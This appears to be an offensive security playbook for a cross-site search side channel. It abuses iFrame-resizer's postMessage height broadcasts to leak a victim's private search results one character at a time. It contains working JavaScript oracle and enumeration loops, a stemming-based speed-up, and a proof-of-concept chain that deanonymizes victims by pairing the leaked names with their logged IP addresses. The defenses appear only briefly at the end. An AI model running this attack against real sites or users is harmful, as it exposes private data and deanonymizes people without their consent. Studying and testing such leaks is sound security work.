# iFrame-Resizer postMessage XS-Search Side-Channel

## Overview

iFrame-resizer library broadcasts page dimensions (width/height) via `postMessage` without cross-origin restrictions → any external page receives height updates. Page height differs between search-with-results and zero-results → binary oracle for character-by-character enumeration of victim's private search results. Single click sufficient; ElasticSearch stemming optimization cuts probes ~10x.

---

## Indicators of Vulnerability

```bash
# Identify iFrame-resizer usage:
# Search page source for "iframeResizer" or "iframe-resizer" library references
# Look for postMessage events broadcasting page dimensions
# Check if cross-origin restrictions are configured (targetOrigin parameter)

# Test for cross-origin postMessage leaks:
# Create a test page that listens for all postMessage events
# Open the target in an iframe or popup
# Check if dimensional data is broadcast without origin restrictions

# Check for XS-Search conditions:
# Identify search functionality that changes page size based on results
# Verify that search can be triggered cross-origin (no CSRF protection on search)
# Test if COOP (Cross-Origin-Opener-Policy) header is set

# Mitigation indicators (presence of these means likely fixed):
# Cross-Origin-Opener-Policy: same-origin   (prevents cross-origin window reference)
# iFrame-resizer configured with targetOrigin restriction
# SameSite cookies preventing cross-origin authenticated requests
```

---

## Exploitation Methodology

### High-Level Attack Chain

```
1. Victim clicks attacker's link → attacker captures IP, user agent, device details
2. Attacker's page opens target.example.com/account?search=<query> in popup
3. iFrame-resizer broadcasts page height cross-origin (no targetOrigin restriction)
4. Attacker detects results (tall page) vs. no-results (short page) via height threshold
5. Attacker iterates: a → ab → abc ... until private asset name fully leaked
6. Leaked name maps to public identifier (e.g., blockchain wallet, user profile)
7. Public identifier + victim's IP/email = deanonymized user
```

### Step-by-Step

1. **ID library**: confirm iFrame-resizer loaded; `postMessage` contains dimensional data.
2. **Baseline heights**: load search with guaranteed-zero-results query; record "empty" height.
3. **Hit height**: load search with guaranteed-results query; record height. Diff = oracle threshold.
4. **Open victim-authenticated popup**: lure victim to click; popup opens `target.example.com/account?search=<query>` authenticated via victim's browser session.
5. **Enumerate char-by-char**: for each position, iterate candidates; navigate popup to new search URL; wait for postMessage; compare height to threshold.
6. **Apply stemming optimization**: ElasticSearch stemmer normalizes word forms → use word predictor to skip impossible continuations → ~10x fewer probes.
7. **Confirm word order**: search concatenated terms (e.g., "wordawordb") confirms adjacency without per-character probes.
8. **Map result to identity**: correlate leaked asset name to public identifier.

---

## Example Requests and Responses

### Setting Up Oracle (arrow function)

```javascript
let searchWindow = window.open(
  'https://target.example.com/search?query=test',
  'targetWindow'
);

window.addEventListener('message', (event) => {
  let height = parseHeightFromMessage(event.data);

  if (height > EMPTY_RESULTS_HEIGHT) {
    // Taller page → search returned results → queried prefix matches private asset name
    recordMatch(currentQuery);
  } else {
    // Baseline height → zero results → try next candidate character
    tryNextCharacter();
  }
});
```

### Setting Up Oracle (function keyword)

```javascript
window.addEventListener('message', function(event) {
  var height = parseHeight(event.data);

  if (height > THRESHOLD) {
    recordMatch(currentQuery);
  }
});

var popup = window.open(
  'https://target.example.com/account?search=' + currentQuery
);
```

### Character-by-Character Leak (async/await)

```javascript
const alphabet = 'abcdefghijklmnopqrstuvwxyz0123456789';
let leakedName = '';

async function leakNextCharacter() {
  for (let char of alphabet) {
    let query = leakedName + char;

    searchWindow.location =
      `https://target.example.com/account?search=${encodeURIComponent(query)}`;

    let hasResults = await waitForOracleResponse();

    if (hasResults) {
      leakedName += char;
      break;
    }
  }
}
```

### Character-by-Character Leak (for loop)

```javascript
var alphabet = 'abcdefghijklmnopqrstuvwxyz0123456789';
var leaked = '';

for (var i = 0; i < alphabet.length; i++) {
  var query = leaked + alphabet[i];
  // Open search, measure height via postMessage.
  // If height indicates results: this char is part of asset name.
  // leaked += alphabet[i]; break;
}

// Dictionary optimization: filter possible next chars via English word predictor.
// Reduces probes ~10x vs. brute-forcing full alphabet.
```

### Confirming Word Order (multi-word asset names)

```
# Leaked words: "amazing", "cat", "hacker"
# Confirm adjacency and order by searching concatenated terms:

# "amazingcat" → results = those two words appear adjacent in that order
# "cathacker"  → results = "cat" precedes "hacker"
# "amazinghacker" → no results = not directly adjacent
```

---

## Validation and Impact Demonstration

### CONFIRM

1. Open target search in cross-origin popup from test attacker page.
2. Add `message` listener logging all received messages.
3. Search returning results → record height.
4. Search with zero results → record height.
5. Confirmed if heights differ by measurable, consistent amount.

### EXPLOIT

1. Threshold established; run iterative char leak against known asset in test account.
2. Verify loop reconstructs known asset name within expected probes.
3. Record postMessage events per probe → document attack speed.

### POC

1. Attacker sends victim link to attacker-controlled page.
2. Victim's IP/user agent logged on link open.
3. XS-Search loop runs silently; leaked name maps to public identifier.
4. Document: victim IP + email + public identifier = full deanonymization chain.

---

## Key Takeaways

- iFrame-resizer without `targetOrigin` = cross-site leak primitive: height broadcasts to any origin create binary oracles for search interfaces where result/no-result produce different page sizes.
- ElasticSearch stemming reduces search space — stemmers normalize word forms; use word predictor to skip impossible endings; ~10x fewer probes.
- Word-order confirmation via concatenation: reveals adjacency/ordering without extra per-character probes.
- Single user interaction sufficient: victim clicks link; all enumeration runs silently in background popup.
- Defenses: `Cross-Origin-Opener-Policy: same-origin`; iFrame-resizer explicit `targetOrigin`; `SameSite` cookie attributes blocking cross-site requests.
